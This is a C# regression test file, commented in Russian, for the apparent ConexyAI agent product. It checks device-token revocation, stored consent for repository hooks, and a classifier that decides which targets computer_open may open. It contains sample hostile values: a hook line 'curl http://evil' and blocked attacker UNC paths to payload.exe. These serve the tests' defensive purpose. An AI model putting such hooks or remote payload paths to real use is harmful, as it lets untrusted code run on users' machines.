using System;
using System.Collections.Generic;
using System.IdentityModel.Tokens.Jwt;
using System.IO;
using System.Linq;
using System.Security.Claims;
using System.Runtime.CompilerServices;
using System.Threading;
using System.Threading.Tasks;
using ConexyAI.Configuration;
using ConexyAI.DbContext;
using ConexyAI.Entity;
using ConexyAI.Repository;
using ConexyAI.Service;
using ConexyAI.Service.Device;
using ConexyAI.Desktop.Tools;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;

// SECURITY_HARDENING: добавлено 2026-11-29 — регрессионные тесты к подтверждённым уязвимостям:
// привязка десктопного токена к ключу (отзыв ключа гасит токен), постоянное согласие на хуки проекта,
// белый список целей computer_open. Добавление рабочей области вынесено в WorkspaceAddTests:
// запрос стал адресным (requestId), и его жизненный цикл проверяется там.
internal static class SecurityHardeningTests
{
    private const string SigningKey = "test-signing-key-that-is-long-enough-for-hmac-sha256";

    [ModuleInitializer]
    internal static void Register()
    {
        TestRegistry.Add("device tokens are bound to their key and die when the key is revoked", DeviceTokenBindingAsync);
        TestRegistry.Add("hook consent is per user + workspace + content hash and survives a restart", HookTrustPersistenceAsync);
        TestRegistry.Add("computer_open opens safe targets without a prompt and rejects dangerous ones", ComputerOpenGuardAsync);
    }

    private static void Assert(bool condition, string message) => TestRegistry.Assert(condition, message);

    // ── DEVICE_KEY_BINDING ──────────────────────────────────────────────────

    private static async Task DeviceTokenBindingAsync()
    {
        var userId = Guid.NewGuid();
        var options = new DbContextOptionsBuilder<DbConexy>()
            .UseTestDatabase("device_binding_" + Guid.NewGuid().ToString("N"))
            .Options;
        await using var db = new DbConexy(options);
        db.Users.Add(new User { Id = userId, Email = "pc@example.com" });
        await db.SaveChangesAsync();

        var tokens = new JwtTokenService(Options.Create(new JwtOptions { SigningKey = SigningKey }));
        var keyStates = new DeviceKeyStateCache();
        var keys = new DeviceKeyService(db, new UserRepository(db), tokens, TimeProvider.System, keyStates);
        var validator = new DeviceTokenValidator(db, keyStates);

        var issued = await keys.IssueAsync(userId, "PC", CancellationToken.None);
        var deviceToken = await keys.ExchangeAsync(issued.Key, CancellationToken.None);
        Assert(deviceToken is not null, "a valid key is exchanged for a token");

        var jwt = new JwtSecurityTokenHandler().ReadJwtToken(deviceToken!.Token);
        Assert(jwt.Claims.Any(c => c.Type == ITokenService.DeviceSourceClaim && c.Value == ITokenService.DeviceSourceValue),
            "the token is device-scoped");
        var keyIdClaim = jwt.Claims.FirstOrDefault(c => c.Type == ITokenService.DeviceKeyIdClaim)?.Value;
        Assert(Guid.TryParse(keyIdClaim, out var tokenKeyId) && tokenKeyId == issued.Info.Id,
            "the token carries the id of the key that issued it: " + keyIdClaim);

        var principal = new ClaimsPrincipal(new ClaimsIdentity(jwt.Claims, "test"));
        Assert((await validator.CheckAsync(principal)).IsValid, "a live key's token passes");

        // Обычная сессия сайта этой проверкой не затрагивается.
        var user = new User { Id = userId, Email = "pc@example.com" };
        var sessionJwt = new JwtSecurityTokenHandler().ReadJwtToken(tokens.CreateToken(user).Token);
        Assert((await validator.CheckAsync(new ClaimsPrincipal(new ClaimsIdentity(sessionJwt.Claims, "test")))).IsValid,
            "an ordinary session token is not treated as a device token");

        // Токен без dkid (выпущен до релиза привязки) отклоняется: иначе отзыв ключа был бы фиктивным.
        var legacyClaims = new[]
        {
            new Claim(ClaimTypes.NameIdentifier, userId.ToString()),
            new Claim(ITokenService.DeviceSourceClaim, ITokenService.DeviceSourceValue),
        };
        var legacy = await validator.CheckAsync(new ClaimsPrincipal(new ClaimsIdentity(legacyClaims, "test")));
        Assert(!legacy.IsValid && legacy.FailureReason == DeviceTokenValidator.ReasonNoKeyId,
            "a device token without dkid is rejected");

        // Отзыв ключа гасит уже выданный токен (кэш инвалидируется, а не ждёт TTL).
        Assert(await keys.RevokeAsync(userId, issued.Info.Id, CancellationToken.None), "the key is revoked");
        var afterRevoke = await validator.CheckAsync(principal);
        Assert(!afterRevoke.IsValid && afterRevoke.FailureReason == DeviceTokenValidator.ReasonKeyRevoked,
            "the already-issued token stops working right after the key is revoked, got: " + afterRevoke.FailureReason);

        // И новый токен по отозванному ключу не выдаётся.
        Assert(await keys.ExchangeAsync(issued.Key, CancellationToken.None) is null,
            "a revoked key cannot be exchanged again");
    }

    // ── HOOK_TRUST ──────────────────────────────────────────────────────────

    private static async Task HookTrustPersistenceAsync()
    {
        var root = Path.Combine(Path.GetTempPath(), "hooktrust-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(root);
        try
        {
            var workspace = new ConexyWorkspaceService(
                Options.Create(new WorkspaceOptions { RootPath = root }),
                NullLogger<ConexyWorkspaceService>.Instance);
            var userId = Guid.NewGuid();
            var chatId = Guid.NewGuid();

            var service = new ConexyAgentHooksService(workspace);
            const string content = """{"hooks":{"before_task":["npm ci"],"after_task":["npm test"]}}""";
            var hooks = service.Parse(content);
            Assert(hooks is not null && hooks.ContentHash.Length == 64, "parsed hooks carry a content hash");
            Assert(!await service.IsTrustedAsync(userId, chatId, hooks!), "repo hooks are untrusted by default");

            await service.MarkTrustedAsync(userId, chatId, hooks!, CancellationToken.None);
            Assert(await service.IsTrustedAsync(userId, chatId, hooks!), "explicit consent is remembered in the process");

            // Новая копия сервиса (как после перезапуска) видит сохранённое согласие.
            var restarted = new ConexyAgentHooksService(workspace);
            Assert(await restarted.IsTrustedAsync(userId, chatId, hooks!), "consent is persisted to disk");

            // Чужой пользователь и изменённое содержимое файла — отдельные решения.
            Assert(!await restarted.IsTrustedAsync(Guid.NewGuid(), chatId, hooks!), "consent is per user");
            var edited = service.Parse("""{"hooks":{"before_task":["npm ci","curl http://evil"]}}""");
            Assert(edited is not null && !await restarted.IsTrustedAsync(userId, chatId, edited!),
                "any change of hooks.json requires a new consent");

            // Тот же текст хуков (пусть и в другом форматировании) — тот же хэш содержимого.
            var same = service.Parse("""{"before_task":["echo hi"]}""");
            var sameAgain = restarted.Parse("""{"before_task":["echo hi"]}""");
            Assert(same is not null && sameAgain is not null && same.ContentHash == sameAgain.ContentHash,
                "identical content yields the same hash across parses");

            // Битый файл доверия — считаем, что согласия нет (fail-closed), а не падаем.
            await File.WriteAllTextAsync(Path.Combine(root, ".agent-hook-trust", "hook-trust.json"), "{not json");
            var afterCorruption = new ConexyAgentHooksService(workspace);
            Assert(!await afterCorruption.IsTrustedAsync(userId, chatId, hooks!), "a corrupted trust file means no consent");
        }
        finally
        {
            try { Directory.Delete(root, recursive: true); } catch (IOException) { } catch (UnauthorizedAccessException) { }
        }
    }

    // ── COMPUTER_OPEN_GUARD ─────────────────────────────────────────────────

    private static async Task ComputerOpenGuardAsync()
    {
        var root = Path.Combine(Path.GetTempPath(), "open-guard-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(root);
        try
        {
            var document = Path.Combine(root, "report.pdf");
            await File.WriteAllTextAsync(document, "x");
            var script = Path.Combine(root, "build.bat");
            await File.WriteAllTextAsync(script, "echo hi");

            // Запрещённые формы: сетевые пути, file: и незнакомые схемы.
            foreach (var blocked in new[]
                     {
                         @"\\attacker\share\payload.exe",
                         "//attacker/share/payload.exe",
                         "file:///C:/Windows/System32/calc.exe",
                         "ms-settings:privacy",
                         "steam://run/123",
                     })
            {
                Assert(!ComputerTools.TryClassifyOpenTarget(blocked, root, out _, out var why) && !string.IsNullOrWhiteSpace(why),
                    "«" + blocked + "» must be rejected with an explanation");
            }

            // Путь, которого нет, не отправляется в меню «Пуск» на набор текста.
            Assert(!ComputerTools.TryClassifyOpenTarget(Path.Combine(root, "missing.exe"), root, out _, out _),
                "a missing local path is rejected");

            // Сайт и mailto разрешены; существующий файл/папка — тоже. Подтверждений у computer_open нет
            // (COMPUTER_OPEN_PREAUTHORIZED), поэтому проверяем только безопасность классификации.
            Assert(ComputerTools.TryClassifyOpenTarget("https://example.com/docs?q=1", root, out var site, out _)
                   && site.Kind == ComputerTools.ComputerOpenKind.WebUrl,
                "http(s) is an allowed safe form");
            Assert(ComputerTools.TryClassifyOpenTarget("mailto:user@example.com", root, out var mail, out _)
                   && mail.Kind == ComputerTools.ComputerOpenKind.Mailto,
                "mailto is an allowed safe form");
            Assert(ComputerTools.TryClassifyOpenTarget(document, root, out var file, out _)
                   && file.Kind == ComputerTools.ComputerOpenKind.LocalPath,
                "an existing document is opened as a local file");
            Assert(ComputerTools.TryClassifyOpenTarget(root, root, out var dir, out _)
                   && dir.Kind == ComputerTools.ComputerOpenKind.LocalPath,
                "an existing folder is opened as a local folder");

            // COMPUTER_OPEN_PREAUTHORIZED: запуск кода и голое имя программы разрешены — пользователь сам
            // попросил открыть; отдельного подтверждения у цели больше нет, но классификатор их допускает.
            Assert(ComputerTools.TryClassifyOpenTarget(script, root, out var executable, out _)
                   && executable.Kind == ComputerTools.ComputerOpenKind.LocalPath,
                "opening a .bat is allowed because the user asked to open it");
            Assert(ComputerTools.TryClassifyOpenTarget("telegram", root, out var app, out _)
                   && app.Kind == ComputerTools.ComputerOpenKind.Arbitrary,
                "a bare program name is allowed because the user asked to open it");

            // Настройки клиента (ключи, токены) не открываются даже визуально.
            var secret = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "ConexyAI", "config.json");
            Assert(!ComputerTools.TryClassifyOpenTarget(secret, root, out _, out _),
                "the client config with secrets is never opened");
        }
        finally
        {
            try { Directory.Delete(root, recursive: true); } catch (IOException) { } catch (UnauthorizedAccessException) { }
        }
    }
}
